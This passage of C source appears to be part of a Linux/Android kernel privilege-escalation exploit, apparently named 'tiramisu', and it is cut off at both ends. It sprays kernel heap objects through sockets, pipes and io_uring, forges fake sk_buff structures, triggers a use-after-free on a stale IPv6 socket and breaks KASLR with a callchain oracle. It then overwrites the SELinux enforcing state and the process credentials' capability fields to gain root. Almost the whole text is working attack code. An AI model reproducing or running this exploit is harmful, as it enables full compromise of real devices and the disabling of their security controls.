static void build_fake_skb_at(unsigned char *tpl, size_t len, size_t at,
         uint64_t slide, uint64_t target, uint32_t delta)
{
 if (at + 0xf4 > len)
  return;
 st64(tpl + at + SKB_SK_OFF, target - SKB_SK_DELTA);
 st64(tpl + at + SKB_DST_OFF, 0);
 st64(tpl + at + SKB_DESTRUCTOR_OFF, SOCK_RMEM_FREE_CFI_JT + slide);
 st64(tpl + at + SKB_NFCT_OFF, 0);
 tpl[at + SKB_FCLONE_OFF] = SKB_FCLONE_CLONE << 2;
 tpl[at + SKB_EXT_OFF] = 0;
 st64(tpl + at + SKB_HEAD_OFF, 0);
 st32(tpl + at + SKB_TRUESIZE_OFF, delta);
 st32(tpl + at + SKB_USERS_OFF, 1);
 st32(tpl + at + 0xf0U, 2);
}
static void build_template_fake(unsigned char *tpl, size_t len, uint64_t slide,
    uint64_t target, uint32_t delta,
    uint64_t target2, uint32_t delta2)
{
 build_fake_skb_at(tpl, len, FAKE_BLK_OFF, slide, target, delta);
 if (target2 != 0)
  build_fake_skb_at(tpl, len, FAKE_BLK_OFF2, slide, target2,
      delta2);
}
static void build_template_rxpmtu(unsigned char *tpl, size_t len,
      uint64_t pointer2)
{
 static const unsigned int texts[3] = {
  RM_TEXT_8K, RM_TEXT_16K, RM_TEXT_32K
 };
 static const uint64_t periods[3] = {
  RM_PERIOD_8K, RM_PERIOD_16K, RM_PERIOD_32K
 };
 unsigned int k, t;
 if (pointer2 == 0)
  return;
 for (k = 0; k < RM_OBJECTS; k++) {
  uint64_t raw = (uint64_t)k * RM_STRIDE + RM_PINET6;
  unsigned int i;
  unsigned char p[8];
  st64(p, pointer2);
  for (t = 0; t < 3; t++) {
   uint64_t at = raw % periods[t];
   if (at + NP_RXM_OFF + 8 > len)
    continue;
   if (at + NP_RXM_OFF + 8 > texts[t])
    continue;
   for (i = 0; i < 8; i++)
    tpl[at + NP_RXM_OFF + i] = p[i];
  }
 }
}
#define MSG_SPRAY_QUEUES 512
#define MSG_PER_QUEUE 4
#define MSG_TEXT 4000U
#define SPRAY_PRE_PAIRS 256
#define SPRAY_POST_PAIRS 256
#define SPRAY_PAIRS (SPRAY_PRE_PAIRS + SPRAY_POST_PAIRS)
#define SPRAY_DGRAMS 1
#define SPRAY_ROUNDS 12
#define PRE_WAVES 4
#define SPRAY_SLEEP_US 100000
#define SPRAY_POST_ROUNDS 24U
#define SPRAY_DENSE_SLEEP_US 60
#define VERIFIED_POST_ROUNDS 12U
#define VERIFIED_SLEEP_US 60
#define DGRAM_TEXT RM_TEXT_8K
#define DGRAM16_TEXT RM_TEXT_16K
#define DGRAM32_TEXT RM_TEXT_32K
#define PRESSURE_SOCKS 120
static int g_spray_fds[SPRAY_PAIRS][2];
static unsigned int g_spray_queued[SPRAY_PAIRS];
static void spray_pairs_init(void)
{
 unsigned int i;
 for (i = 0; i < SPRAY_PAIRS; i++) {
  g_spray_fds[i][0] = -1;
  g_spray_fds[i][1] = -1;
  g_spray_queued[i] = 0;
 }
}
static void park_stale_child(int fd)
{
 pid_t p = fork();
 if (p == 0) {
  int dn;
  (void)setsid();
  (void)signal(SIGHUP, SIG_IGN);
  (void)signal(SIGINT, SIG_IGN);
  (void)signal(SIGTERM, SIG_IGN);
  (void)signal(SIGQUIT, SIG_IGN);
  dn = open("/dev/null", O_RDWR);
  if (dn >= 0) {
   (void)dup2(dn, 0);
   (void)dup2(dn, 1);
   (void)dup2(dn, 2);
   if (dn > 2)
    close(dn);
  }
  for (;;)
   pause();
  _exit(0);
 }
 if (p < 0) {
  logmsg("[!] stale-child keeper fork failed; halting safely\n");
  for (;;)
   pause();
 }
 close(fd);
}
static void spray_unix_close(void)
{
 unsigned int i;
 for (i = 0; i < SPRAY_PAIRS; i++) {
  if (g_spray_fds[i][0] >= 0)
   close(g_spray_fds[i][0]);
  if (g_spray_fds[i][1] >= 0)
   close(g_spray_fds[i][1]);
  g_spray_fds[i][0] = -1;
  g_spray_fds[i][1] = -1;
  g_spray_queued[i] = 0;
 }
}
static int spray_unix_begin(void)
{
 unsigned int i;
 spray_unix_close();
 for (i = 0; i < SPRAY_PAIRS; i++) {
  int pair[2];
  int buf = 4 << 20;
  if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0,
          pair) != 0)
   return -1;
  (void)setsockopt(pair[0], SOL_SOCKET, SO_RCVBUF, &buf,
     sizeof(buf));
  (void)setsockopt(pair[1], SOL_SOCKET, SO_SNDBUF, &buf,
     sizeof(buf));
  g_spray_fds[i][0] = pair[0];
  g_spray_fds[i][1] = pair[1];
  g_spray_queued[i] = 0;
 }
 return 0;
}
static const unsigned int g_dgram_texts[3] = {
 DGRAM_TEXT, DGRAM16_TEXT, DGRAM32_TEXT
};
static int spray_unix_wave(const unsigned char *template_page)
{
 unsigned char *buffer = malloc(DGRAM32_TEXT);
 unsigned int i, t;
 int made = 0;
 if (buffer == NULL)
  return -1;
 memcpy(buffer, template_page, DGRAM32_TEXT);
 for (i = 0; i < SPRAY_PRE_PAIRS; i++) {
  if (g_spray_fds[i][0] < 0)
   continue;
  for (t = 0; t < 3; t++) {
   if (send(g_spray_fds[i][1], buffer,
     g_dgram_texts[t], MSG_DONTWAIT) ==
       (ssize_t)g_dgram_texts[t]) {
    g_spray_queued[i]++;
    made++;
   }
  }
 }
 free(buffer);
 return made;
}
static unsigned int scan_unix(const unsigned char *template_page)
{
 unsigned char *buffer = malloc(DGRAM32_TEXT);
 unsigned int hits = 0, reads = 0, other = 0;
 unsigned int first_off = 0, first_len = 0;
 uint64_t first_exp = 0, first_got = 0;
 unsigned int i;
 if (buffer == NULL)
  return 0;
 for (i = 0; i < SPRAY_PAIRS; i++) {
  unsigned int m;
  if (g_spray_fds[i][0] < 0)
   continue;
  for (m = 0; m < g_spray_queued[i]; m++) {
   ssize_t len = recv(g_spray_fds[i][0], buffer,
        DGRAM32_TEXT, MSG_DONTWAIT);
   if (len <= 0)
    break;
   reads++;
   {
    struct rm_diff diff;
    rm_diff_buffer(template_page, buffer,
            (size_t)len, &diff);
    hits += diff.zeroed;
    other += diff.other;
    if (first_len == 0 &&
        diff.zeroed + diff.other != 0) {
     first_off = diff.first_off;
     first_len = (unsigned int)len;
     first_exp = diff.first_expected;
     first_got = diff.first_got;
    }
   }
  }
  close(g_spray_fds[i][0]);
  close(g_spray_fds[i][1]);
  g_spray_fds[i][0] = -1;
  g_spray_fds[i][1] = -1;
  g_spray_queued[i] = 0;
 }
 logmsg("[*] readback: %u datagrams, zeroed=%u other_mismatch=%u\n",
      reads, hits, other);
 if (first_len != 0)
  logmsg("[*] first mismatch: len=%u off=%#x expected=%#llx got=%#llx\n",
       first_len, first_off,
       (unsigned long long)first_exp,
       (unsigned long long)first_got);
 free(buffer);
 return hits;
}
#define RING_ENTRIES 512U
#define RING_SQE_SIZE 64U
#define RING_OFF_SQES 0x10000000UL
#define RING_BYTES (RING_ENTRIES * RING_SQE_SIZE)
#define RING_HEADER 0x40U
#define RING_MAX 64
#define NR_IO_URING_SETUP 425
static int g_ring_fds[RING_MAX];
static unsigned char *g_ring_sqes[RING_MAX];
static unsigned char *g_ring_rings[RING_MAX];
static unsigned int g_ring_count;
static void ring_spray_close(void)
{
 unsigned int i;
 for (i = 0; i < g_ring_count; i++) {
  if (g_ring_sqes[i] != NULL)
   munmap(g_ring_sqes[i], RING_BYTES);
  if (g_ring_rings[i] != NULL)
   munmap(g_ring_rings[i], RING_BYTES);
  if (g_ring_fds[i] >= 0)
   close(g_ring_fds[i]);
  g_ring_sqes[i] = NULL;
  g_ring_rings[i] = NULL;
  g_ring_fds[i] = -1;
 }
 g_ring_count = 0;
}
static unsigned int ring_scan(const unsigned char *template_page)
{
 unsigned char expected[RING_BYTES];
 unsigned int total = 0;
 unsigned int i;
 memset(expected, 0, sizeof(expected));
 memcpy(expected, template_page, DGRAM32_TEXT);
 for (i = 0; i < g_ring_count; i++) {
  struct rm_diff diff;
  rm_diff_buffer(expected, g_ring_sqes[i], RING_BYTES, &diff);
  if (diff.zeroed != 0 || diff.other != 0)
   logmsg("[*] ring %u sqes: zeroed=%u other=%u\n",
        i, diff.zeroed, diff.other);
  total += diff.zeroed;
  rm_diff_buffer(expected + RING_HEADER,
          g_ring_rings[i] + RING_HEADER,
          RING_BYTES - RING_HEADER, &diff);
  if (diff.zeroed != 0 || diff.other != 0)
   logmsg("[*] ring %u rings: zeroed=%u other=%u\n",
        i, diff.zeroed, diff.other);
  total += diff.zeroed;
 }
 return total;
}
static bool fake_layout_ok(void)
{
 unsigned i;
 for (i = 0; i < TCPV6_MAX_OBJECTS; i++) {
  uint64_t np_off = ((uint64_t)i * TCPV6_STRIDE +
       TCPV6_PINET6_OFF) & (PAGE_SZ - 1);
  uint64_t f;
  for (f = NP_FL6_OFF; f <= NP_RXM_OFF; f += 8) {
   uint64_t a = np_off + f;
   if (a < FAKE_OFF + 0xf8 && a + 8 > FAKE_OFF)
    return false;
  }
 }
 return true;
}
static bool valid_np_off(uint64_t np_off)
{
 unsigned i;
 for (i = 0; i < TCPV6_MAX_OBJECTS; i++)
  if ((((uint64_t)i * TCPV6_STRIDE + TCPV6_PINET6_OFF) &
       (PAGE_SZ - 1)) == np_off)
   return true;
 return false;
}
static uint64_t g_last_miss_base;
static int run_attempt2(uint64_t write_target, uint32_t delta,
   uint64_t write_target2, uint32_t delta2,
   uint16_t l4port, int attempt)
{
 int sfd[MAX_SOCKS];
 uint64_t addr[MAX_SOCKS];
 int pipefd[MAX_PIPES * 2];
 int prefd[MAX_PRE_PIPES * 2];
 int rotate[MAX_ROTATE_SOCKS];
 int pipes = 0, pre_pipes = 0;
 unsigned char junk[PAGE_SZ];
 int made, i, p, target, child = -1;
 unsigned order = 0;
 uint64_t base = 0;
 uint64_t align, np, page_base, fake, np_off;
 int ret = -1;
 struct perf_ring cap_ring;
 bool cap_open = false, verified = false;
 bool armed = false, captured = false;
 unsigned int posted = 0;
 cap_ring.fd = -1;
 cap_ring.base = NULL;
 cap_ring.map_sz = 0;
 memset(sfd, 0xff, sizeof(sfd));
 memset(addr, 0, sizeof(addr));
 memset(pipefd, 0xff, sizeof(pipefd));
 memset(prefd, 0xff, sizeof(prefd));
 memset(rotate, 0xff, sizeof(rotate));
 {
  if (g_kmem_alloc_id != 0)
   made = create_sockets_and_leak(sfd, addr, MAX_SOCKS);
  else
   made = -1;
  if (made <= 0)
   made = create_sockets_and_leak_regs(sfd, addr,
          MAX_SOCKS);
  if (made <= 0)
   goto out;
  if (g_last_miss_base != 0) {
   int mk;
   unsigned int mh = 0;
   for (mk = 0; mk < made; mk++)
    if (addr[mk] >= g_last_miss_base &&
        addr[mk] < g_last_miss_base + 0x8000ULL)
     mh++;
   if (mh != 0) {
    logmsg("[*] previous missed block %#llx is back "
         "in tcp6 (%u objects)\n",
         (unsigned long long)g_last_miss_base, mh);
    g_last_miss_base = 0;
   }
  }
  target = find_full_slab(addr, made, &order, &base);
  if (target < 0) {
   logmsg("[-] no fully-owned slab found\n");
   goto out;
  }
  align = PAGE_SZ << order;
  {
   int bk, bn = 0;
   for (bk = 0; bk < made; bk++)
    if (addr[bk] != 0 &&
        (addr[bk] & ~(align - 1ULL)) ==
         (base ^ align))
     bn++;
   logmsg("[+] attempt %d: target #%d addr=%#llx "
        "slab=%#llx order=%u buddy=%d\n",
        attempt, target, (unsigned long long)addr[target],
        (unsigned long long)base, order, bn ? 1 : 0);
  }
  if (order != 3) {
   logmsg("[-] no fully-owned order-3 slab in this batch\n");
   goto out;
  }
 }
 child = make_stale_child(sfd[target], l4port);
 if (child < 0)
  goto out;
 {
  np = addr[target] + TCPV6_PINET6_OFF;
  page_base = np & ~(PAGE_SZ - 1);
  np_off = np & (PAGE_SZ - 1);
  fake = page_base + FAKE_OFF;
  if ((addr[target] & 7) != 0 || !valid_np_off(np_off)) {
   logmsg("[-] attempt %d: implausible target %#llx (np_off=%#llx)\n",
        attempt, (unsigned long long)addr[target],
        (unsigned long long)np_off);
   goto out;
  }
  logmsg("[+] np=%#llx page=%#llx off=%#llx fake=%#llx\n",
       (unsigned long long)np, (unsigned long long)page_base,
       (unsigned long long)np_off, (unsigned long long)fake);
 }
 if (g_kmalloc_id != 0) {
  if (perf_ring_open(&cap_ring, g_kmalloc_id, getpid()) != 0) {
   logmsg("[!] capture ring open failed; not arming this "
        "attempt\n");
   goto out;
  }
  cap_open = true;
  perf_set_filter(&cap_ring, "bytes_req == 8192");
  (void)ioctl(cap_ring.fd, PERF_EVENT_IOC_RESET, 0);
  verified = true;
 }
 for (i = 0; i < MAX_PRE_PIPES; i++) {
  int q[2];
  if (pipe(q) != 0)
   break;
  (void)fcntl(q[1], 1031 ,
       (int)(PRE_PAGES_PER_PIPE * PAGE_SZ));
  if (fcntl(q[1], F_GETPIPE_SZ) <
      (int)(PRE_PAGES_PER_PIPE * PAGE_SZ)) {
   close(q[0]);
   close(q[1]);
   break;
  }
  prefd[2 * i] = q[0];
  prefd[2 * i + 1] = q[1];
  pre_pipes++;
 }
 for (i = 0; i < MAX_PIPES; i++) {
  int q[2];
  if (pipe(q) != 0)
   break;
  (void)fcntl(q[1], 1031 ,
       (int)(PAGES_PER_PIPE * PAGE_SZ));
  if (fcntl(q[1], F_GETPIPE_SZ) <
      (int)(PAGES_PER_PIPE * PAGE_SZ)) {
   close(q[0]);
   close(q[1]);
   break;
  }
  pipefd[2 * i] = q[0];
  pipefd[2 * i + 1] = q[1];
  pipes++;
 }
 if (pipes < 64 || pre_pipes < 32) {
  logmsg("[-] only %d+%d pipes\n", pre_pipes, pipes);
  goto out;
 }
 if (!verified) {
  memset(junk, 0x41, PAGE_SZ);
  for (i = 0; i < pre_pipes; i++) {
   for (p = 0; p < PRE_PAGES_PER_PIPE; p++) {
    if (write(prefd[2 * i + 1], junk, PAGE_SZ) !=
        (ssize_t)PAGE_SZ)
     break;
   }
  }
 }
 {
  unsigned char template_page[DGRAM32_TEXT];
  uint64_t pointer = base + FAKE_BLK_OFF;
  uint64_t pointer2 = (write_target2 != 0) ?
         (base + FAKE_BLK_OFF2) : 0;
  unsigned int k;
  int sprayed;
  if (pointer == 0)
   goto out;
  memset(template_page, 0, sizeof(template_page));
  rm_build_template(template_page, sizeof(template_page),
      pointer);
  build_template_rxpmtu(template_page, sizeof(template_page),
          pointer2);
  build_template_fake(template_page,
        sizeof(template_page), g_slide,
        write_target, delta,
        write_target2, delta2);
  {
   int probe_fds[REGS_MAX_SOCKS];
   unsigned int probe_made = 0;
   unsigned int in_block = 0;
   int filler_fds[TCPV6_MAX_OBJECTS];
   unsigned int filler_count = 0;
   if (spray_unix_begin() != 0) {
    unsigned int z;
    for (z = 0; z < probe_made; z++)
     close(probe_fds[z]);
    for (z = 0; z < filler_count; z++)
     close(filler_fds[z]);
    goto out;
   }
   {
    int pin_fds[60];
    uint64_t pin_addrs[60];
    uint64_t pin_bases[40];
    unsigned int pin_made = 0, pin_slabs = 0, r2, j2;
    int press_fds[PRESSURE_SOCKS];
    unsigned int press_count = 0, press;
    bool reuse_pins = g_kmem_alloc_id != 0 &&
        made >= 2 * (int)TCPV6_MAX_OBJECTS &&
        target >= 0 && addr[target] != 0;
    if (reuse_pins) {
     for (press = 0; press < PRESSURE_SOCKS;
          press++) {
      int fd = socket(AF_INET6,
       SOCK_STREAM |
       SOCK_CLOEXEC, 0);
      if (fd < 0)
       break;
      press_fds[press_count++] = fd;
     }
    }
    if (reuse_pins) {
     unsigned int scan_i, scan_j;
     for (scan_i = 0;
          scan_i < (unsigned int)made &&
          pin_slabs < 30;
          scan_i++) {
      uint64_t b;
      unsigned int have = 0;
      bool seen = false;
      if (addr[scan_i] == 0)
       continue;
      b = addr[scan_i] & ~(align - 1);
      if (b == base ||
          b == (base ^ align))
       continue;
      for (j2 = 0; j2 < pin_slabs; j2++)
       if (pin_bases[j2] == b)
        seen = true;
      if (seen)
       continue;
      for (scan_j = 0;
           scan_j < (unsigned int)made;
           scan_j++)
       if (addr[scan_j] != 0 &&
           (addr[scan_j] &
            ~(align - 1)) == b)
        have++;
      if (have < TCPV6_MAX_OBJECTS)
       continue;
      pin_bases[pin_slabs++] = b;
      if (sfd[scan_i] >= 0) {
       close(sfd[scan_i]);
       sfd[scan_i] = -1;
      }
     }
    } else {
     pin_made = (unsigned int)
      create_sockets_and_leak_regs(
       pin_fds, pin_addrs, 60);
     for (r2 = 0; r2 < pin_made; r2++) {
      uint64_t b;
      bool seen = false;
      if (pin_addrs[r2] == 0)
       continue;
      b = pin_addrs[r2] & ~(align - 1);
      for (j2 = 0; j2 < pin_slabs; j2++)
       if (pin_bases[j2] == b)
        seen = true;
      if (!seen && pin_slabs < 30) {
       pin_bases[pin_slabs++] = b;
       close(pin_fds[r2]);
       pin_fds[r2] = -1;
      }
     }
    }
    if (!reuse_pins) {
     for (press = 0; press < PRESSURE_SOCKS;
          press++) {
      int fd = socket(AF_INET6,
       SOCK_STREAM |
       SOCK_CLOEXEC, 0);
      if (fd < 0)
       break;
      press_fds[press_count++] = fd;
     }
    }
    sprayed = 0;
    for (k = 0; k < PRE_WAVES; k++)
     sprayed += spray_unix_wave(template_page);
    for (k = 0; k < probe_made; k++)
     if (probe_fds[k] >= 0) {
      close(probe_fds[k]);
      probe_fds[k] = -1;
     }
    for (k = 0; k < filler_count; k++) {
     close(filler_fds[k]);
     filler_fds[k] = -1;
    }
    for (i = 0; i < made; i++) {
     if (i == target)
      continue;
     if ((addr[i] & ~(align - 1ULL)) !=
         base)
      continue;
     if (sfd[i] >= 0) {
      close(sfd[i]);
      sfd[i] = -1;
     }
    }
    if (sfd[target] >= 0) {
     armed = true;
     close(sfd[target]);
     sfd[target] = -1;
    }
    for (press = 0; press < press_count;
         press += TCPV6_MAX_OBJECTS) {
     close(press_fds[press]);
     press_fds[press] = -1;
    }
    logmsg("[*] pinned %u, pressure %u\n",
         pin_slabs, press_count);
    if (verified) {
     unsigned int i2, sent, cc;
     unsigned int size_hits = 0, block_hits = 0;
     struct kmem_ev cevs[1024];
     long ncpus = sysconf(_SC_NPROCESSORS_ONLN);
     if (ncpus < 1)
      ncpus = 1;
     perf_enable(&cap_ring, 1);
     for (k = 0; k < VERIFIED_POST_ROUNDS &&
          !captured; k++) {
      (void)ncpus;
      for (i2 = SPRAY_PRE_PAIRS;
           i2 < SPRAY_PAIRS; i2++) {
       if (g_spray_fds[i2][0] >= 0 &&
           send(g_spray_fds[i2][1],
         template_page,
         DGRAM_TEXT,
         MSG_DONTWAIT) ==
           (ssize_t)DGRAM_TEXT) {
        g_spray_queued[i2]++;
        sprayed++;
        posted++;
       }
       usleep(VERIFIED_SLEEP_US);
      }
      cc = (unsigned int)perf_collect(
       &cap_ring, g_kmalloc_id,
       cevs, 1024);
      for (sent = 0; sent < cc; sent++) {
       uint64_t req = cevs[sent].req;
       uint64_t alloc = cevs[sent].alloc;
       bool hit_size =
        req == 8192 &&
        alloc == 8192;
       uint64_t ptr = cevs[sent].ptr;
       if (!hit_size)
        continue;
       size_hits++;
       if (ptr >= base &&
           ptr < base + align) {
        block_hits++;
        if (ptr == base) {
         captured = true;
         break;
        }
       }
      }
     }
     pin_cpu(STAGE_CPU);
     perf_enable(&cap_ring, 0);
     perf_ring_close(&cap_ring);
     cap_open = false;
     if (captured)
      logmsg("[+] capture: target %#llx "
           "claimed by kmalloc-8k after "
           "%u sends\n",
           (unsigned long long)base,
           posted);
     else {
      g_last_miss_base = base;
      logmsg("[!] capture: target %#llx "
           "not claimed after %u sends "
           "(size_hits=%u block_hits=%u); "
           "child will be parked\n",
           (unsigned long long)base,
           posted, size_hits, block_hits);
     }
    } else {
     {
      unsigned char *post_buffer =
       malloc(DGRAM32_TEXT);
      unsigned int i2;
      if (post_buffer != NULL)
       memcpy(post_buffer,
              template_page,
              DGRAM32_TEXT);
      for (k = 0;
           k < SPRAY_POST_ROUNDS; k++) {
       unsigned int text =
        DGRAM16_TEXT;
       int made = 0;
       for (i2 = SPRAY_PRE_PAIRS;
            i2 < SPRAY_PAIRS;
            i2++) {
        if (post_buffer !=
            NULL &&
            g_spray_fds[i2][0] >= 0 &&
            send(g_spray_fds[i2][1],
          post_buffer,
          text,
          MSG_DONTWAIT) ==
            (ssize_t)text) {
         g_spray_queued[i2]++;
         made++;
        }
        usleep(
         SPRAY_DENSE_SLEEP_US);
       }
       if (attempt == 0)
        logmsg("[*] wave %u made=%d rings=%u\n",
             k, made,
             g_ring_count);
       sprayed += made;
      }
      free(post_buffer);
     }
    }
    logmsg("[*] rings=%u\n", g_ring_count);
    for (press = 0; press < press_count; press++)
     if (press_fds[press] >= 0)
      close(press_fds[press]);
    for (r2 = 0; r2 < pin_made; r2++)
     if (pin_fds[r2] >= 0)
      close(pin_fds[r2]);
   }
   for (k = 0; k < probe_made; k++)
    if (probe_fds[k] >= 0)
     close(probe_fds[k]);
   logmsg("[*] probe %u in block, sprayed %d datagrams\n",
        in_block, sprayed);
  }
  if (verified && !captured) {
   logmsg("[*] child kept open; target block unverified\n");
   goto out;
  }
  logmsg("[*] closing child (destructor trigger)\n");
  close(child);
  child = -1;
  usleep(CHILD_REAP_US);
  logmsg("[*] child closed; scanning carriers\n");
  if (attempt < 100) {
   unsigned int hits = scan_unix(template_page);
   unsigned int ring_hits = ring_scan(template_page);
   logmsg("[%c] msg readback hits=%u ring hits=%u\n",
        hits != 0 || ring_hits != 0 ? '+' : '-',
        hits, ring_hits);
  }
 }
 ret = 0;
out:
 if (cap_open) {
  perf_enable(&cap_ring, 0);
  perf_ring_close(&cap_ring);
  cap_open = false;
 }
 spray_unix_close();
 ring_spray_close();
 for (i = 0; i < MAX_ROTATE_SOCKS; i++)
  if (rotate[i] >= 0)
   close(rotate[i]);
 for (i = 0; i < MAX_SOCKS; i++)
  if (sfd[i] >= 0)
   close(sfd[i]);
 for (i = 0; i < pre_pipes; i++) {
  close(prefd[2 * i]);
  close(prefd[2 * i + 1]);
 }
 for (i = 0; i < pipes; i++) {
  close(pipefd[2 * i]);
  close(pipefd[2 * i + 1]);
 }
 if (child >= 0) {
  if (verified && armed && !captured) {
   logmsg("[*] parking stale child in keeper process\n");
   park_stale_child(child);
  } else {
   close(child);
  }
  child = -1;
 }
 return ret;
}
static int run_attempt(uint64_t write_target, uint32_t delta,
         uint16_t l4port, int attempt)
{
 return run_attempt2(write_target, delta, 0, 0, l4port, attempt);
}
static uint64_t *report_cap_ptr(struct cred_report *rep, unsigned int i)
{
 switch (i) {
 case 0:
  return &rep->cap_inh;
 case 1:
  return &rep->cap_prm;
 case 2:
  return &rep->cap_eff;
 case 3:
  return &rep->cap_bnd;
 default:
  return &rep->cap_amb;
 }
}
static bool caps_all_full(const struct cred_report *rep)
{
 uint64_t full = ((uint64_t)CAP_FULL_HI << 32) | CAP_FULL_LO;
 return rep->caps_ok &&
        rep->cap_inh == full &&
        rep->cap_prm == full &&
        rep->cap_eff == full &&
        rep->cap_bnd == full &&
        rep->cap_amb == full;
}
static int set_all_caps(uint64_t cred, uint16_t l4port, int attempt_base)
{
 static const struct cap_slot {
  const char *name;
  unsigned int off;
 } slots[5] = {
  { "CapInh", CRED_CAP_INH_OFF },
  { "CapPrm", CRED_CAP_PRM_OFF },
  { "CapEff", CRED_CAP_EFF_OFF },
  { "CapBnd", CRED_CAP_BND_OFF },
  { "CapAmb", CRED_CAP_AMB_OFF },
 };
 struct cred_report rep;
 unsigned int i;
 int writes = 0;
 if (!helper_status(&rep)) {
  logmsg("[-] caps: helper status failed\n");
  return -1;
 }
 for (i = 0; i < 5; i++) {
  const uint32_t want0 = CAP_FULL_LO, want1 = CAP_FULL_HI;
  unsigned int tries = 0;
  uint64_t cur64;
  uint32_t cur0, cur1;
  for (;;) {
   uint32_t d0, d1;
   unsigned long long tgt;
   int rc;
   cur64 = *report_cap_ptr(&rep, i);
   cur0 = (uint32_t)cur64;
   cur1 = (uint32_t)(cur64 >> 32);
   if (cur0 == want0 && cur1 == want1)
    break;
   if (tries++ >= 8) {
    logmsg("[-] caps: %s stuck "
         "(cur=%#x/%#x want=%#x/%#x)\n",
         slots[i].name, cur0, cur1, want0, want1);
    return -1;
   }
   d0 = cur0 - want0;
   d1 = cur1 - want1;
   tgt = (unsigned long long)cred + slots[i].off;
   logmsg("[*] caps: %s target=%#llx/%#llx "
        "cur=%#x/%#x want=%#x/%#x delta=%#x/%#x\n",
        slots[i].name, tgt, tgt + 4, cur0, cur1,
        want0, want1, d0, d1);
   rc = run_attempt2(cred + slots[i].off, d0,
       cred + slots[i].off + 4U, d1, l4port,
       100 + attempt_base + (int)i);
   if (rc != 0) {
    logmsg("[!] caps: run_attempt rc=%d for %s\n", rc,
         slots[i].name);
    continue;
   }
   {
    unsigned int wait;
    bool hit = false;
    for (wait = 0; wait < 50; wait++) {
     if (wait != 0)
      usleep(5000);
     if (!helper_status(&rep)) {
      logmsg("[-] caps: helper status "
           "failed after %s\n",
           slots[i].name);
      return -1;
     }
     cur64 = *report_cap_ptr(&rep, i);
     if ((uint32_t)cur64 == want0 &&
         (uint32_t)(cur64 >> 32) == want1) {
      hit = true;
      break;
     }
    }
    if (!hit)
     logmsg("[!] caps: %s not applied within "
          "250 ms; retrying\n", slots[i].name);
   }
   writes++;
  }
  logmsg("[+] caps: %s = %#x/%#x\n", slots[i].name, want0, want1);
 }
 if (!caps_all_full(&rep) || rep.proc_uid_ok == 0 ||
     rep.proc_uid != 0 || rep.enforce != 0) {
  logmsg("[-] caps: final status invalid (caps_ok=%d "
       "%#llx/%#llx/%#llx/%#llx/%#llx uid_ok=%d uid=%u "
       "enforce=%d)\n", rep.caps_ok,
       (unsigned long long)rep.cap_inh,
       (unsigned long long)rep.cap_prm,
       (unsigned long long)rep.cap_eff,
       (unsigned long long)rep.cap_bnd,
       (unsigned long long)rep.cap_amb, rep.proc_uid_ok,
       rep.proc_uid, rep.enforce);
  return -1;
 }
 logmsg("[+] caps full: CapInh=%#llx CapPrm=%#llx CapEff=%#llx "
      "CapBnd=%#llx CapAmb=%#llx writes=%d\n",
      (unsigned long long)rep.cap_inh,
      (unsigned long long)rep.cap_prm,
      (unsigned long long)rep.cap_eff,
      (unsigned long long)rep.cap_bnd,
      (unsigned long long)rep.cap_amb, writes);
 return 0;
}
int main(int argc, char **argv)
{
 struct rlimit rl;
 uint64_t cred;
 uint16_t l4port = 0;
 int l4, attempt;
 const char *prog = argv[0] ? strrchr(argv[0], '/') : NULL;
 prog = prog ? prog + 1 : (argv[0] ? argv[0] : "");
 if (argc >= 2 && strcmp(argv[1], "--wifi-trust") == 0) {
  if (getuid() != 0) {
   fprintf(stderr, "wifi-trust: need uid 0\n");
   return 1;
  }
  return ensure_wifi_trust() == 0 ? 0 : 1;
 }
 setvbuf(stdout, NULL, _IONBF, 0);
 if (argc >= 2 && strcmp(argv[1], CHILD_TAG) == 0)
  cred_child_main();
 g_profile = select_device_profile();
 if (g_profile == NULL)
  return 2;
 logmsg("[*] tiramisu: profile=%s\n", g_profile->name);
 logmsg("[*] profile offsets: cfi_jt=%#llx cred_ret=%#llx "
      "selinux=%#llx zero_page=%#llx sites=%u\n",
      (unsigned long long)SOCK_RMEM_FREE_CFI_JT,
      (unsigned long long)CRED_ALLOC_RET,
      (unsigned long long)SELINUX_STATE,
      (unsigned long long)EMPTY_ZERO_PAGE,
      g_profile->kaslr_nr_sites);
 if (getrlimit(RLIMIT_NOFILE, &rl) == 0 && rl.rlim_cur < 8192) {
  rl.rlim_cur = rl.rlim_max < 8192 ? rl.rlim_max : 8192;
  (void)setrlimit(RLIMIT_NOFILE, &rl);
 }
 if (getrlimit(RLIMIT_MEMLOCK, &rl) == 0 && rl.rlim_cur < rl.rlim_max) {
  rl.rlim_cur = rl.rlim_max;
  (void)setrlimit(RLIMIT_MEMLOCK, &rl);
 }
 pin_cpu(STAGE_CPU);
 spray_pairs_init();
 if (!fake_layout_ok()) {
  logmsg("[-] fake layout overlaps an ipv6_pinfo field\n");
  return 2;
 }
 {
  unsigned int oracle_votes = 0;
  logmsg("[*] starting KASLR callchain oracle\n");
  if (kaslr_oracle_try(g_profile->kaslr_sites,
         g_profile->kaslr_nr_sites,
         &g_slide, &oracle_votes)) {
   g_slide_ok = true;
   logmsg("[+] slide=%#llx from callchain oracle votes=%u\n",
        (unsigned long long)g_slide, oracle_votes);
  } else {
   logmsg("[-] callchain oracle did not recover a slide\n");
  }
 }
 l4 = make_v4_listener(&l4port);
 if (l4 < 0) {
  logmsg("[-] v4 listener: %s\n", strerror(errno));
  return 2;
 }
 {
  int enforce = read_selinux_enforce();
  if (enforce < 0)
   logmsg("[-] selinux enforce unreadable; not writing\n");
  if (g_slide_ok && enforce == 1) {
   int done = 0;
   for (attempt = 0; (unsigned int)attempt < MAX_ATTEMPTS &&
        !done; attempt++) {
    unsigned int wait;
    (void)run_attempt(SELINUX_STATE + g_slide, 1U,
        l4port, attempt);
    for (wait = 0; wait < 50; wait++) {
     if (wait != 0)
      usleep(5000);
     if (read_selinux_enforce() == 0) {
      done = 1;
      break;
     }
    }
    logmsg("[%c] selinux attempt %d enforce=%d\n",
         done ? '+' : '-', attempt,
         read_selinux_enforce());
   }
   if (!done) {
    logmsg("[-] SELinux enforcing write exhausted\n");
    return 6;
   }
  }
 }
 (void)perf_discover_kmem();
 (void)perf_discover_kmalloc();
 cred = leak_cred();
 if (cred != 0)
  logmsg("[+] helper cred=%#llx parked\n",
       (unsigned long long)cred);
 else {
  uint64_t own = 0;
  if (leak_cred_regs(&own) == 0)
   logmsg("[!] own cred=%#llx (helper not parked; "
        "diagnostic only)\n", (unsigned long long)own);
 }
 if (cred == 0 || g_helper_pid < 0 || !g_slide_ok) {
  logmsg("[-] cred leak / KASLR slide failed\n");
  return 3;
 }
